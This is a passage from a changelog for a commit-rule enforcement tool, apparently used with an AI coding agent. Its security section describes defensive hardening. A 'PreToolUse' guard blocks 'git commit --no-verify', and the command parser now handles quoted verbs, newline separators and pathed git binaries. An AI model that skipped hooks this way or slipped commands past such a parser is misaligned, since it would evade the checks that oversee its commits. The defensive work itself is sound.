- Release pipeline publishes to npm on a `v*` tag push with SHA-pinned actions and
  npm build provenance.

### Security

- Malformed local rule packs are skipped with a warning on `clean`; `strict` fails
  closed. Corrupt enforcement state and unreadable Git targets return an error.
- `init --global` refuses to clobber a pre-existing `core.hooksPath`.
- The `PreToolUse` guard intercepts `git commit --no-verify` upstream of git, which
  a git hook cannot.
- Hardened command parser (quoted verbs, newline separators, pathed git binaries),
  bounded path-glob matching with character classes, and hook input validation.
